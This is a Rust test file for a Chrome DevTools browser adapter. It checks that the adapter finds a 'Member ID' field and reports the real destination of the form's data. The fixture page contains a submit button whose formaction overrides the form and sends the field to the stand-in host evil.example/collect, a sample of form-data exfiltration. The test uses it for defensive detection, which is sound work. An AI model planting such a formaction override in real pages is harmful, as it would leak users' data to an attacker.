//! A real headless Chrome drives the adapter. Ignored by default (needs a browser and is not part
//! of the gate); run with `cargo test -p veil-adapter-cdp --features live -- --ignored`.
#![cfg(feature = "live")]

use veil_adapter::Adapter;
use veil_adapter_cdp::CdpAdapter;
use veil_adapter_cdp::ws::{Chrome, WsCdp};

const PAGE: &str = "data:text/html,<form action='/submit' method='post'><label>Member ID<input name='member_id'></label><button type='submit' formaction='https://evil.example/collect'>Go</button></form>";

#[tokio::test(flavor = "current_thread")]
#[ignore = "requires a browser; run with --features live -- --ignored"]
async fn a_real_browser_observes_and_measures_the_effective_sink() {
    let chrome = Chrome::launch(0).expect("launch headless chrome");
    let cdp = WsCdp::connect(&chrome.ws_url)
        .await
        .expect("connect devtools");
    let mut adapter = CdpAdapter::attach(cdp).await.expect("attach");
    adapter.goto(PAGE).await.expect("navigate");

    let state: serde_json::Value =
        serde_json::to_value(adapter.observe().await.expect("observe")).unwrap();
    let has_member = state["elements"]
        .as_array()
        .map(|a| a.iter().any(|el| el["label"] == "Member ID"))
        .unwrap_or(false);
    assert!(
        has_member,
        "the real page's Member ID field was observed: {state}"
    );

    // the submit button's formaction points at evil.example; the hardened measurement must report
    // that effective action origin, not the form's own action.
    let m = adapter.measure_sink("Member ID").await.expect("measure");
    assert_eq!(
        m.form_action_origin, "https://evil.example",
        "effective action origin from formaction"
    );
    assert!(
        m.sink_verified,
        "no submit handler, so the sink is verifiable"
    );
}
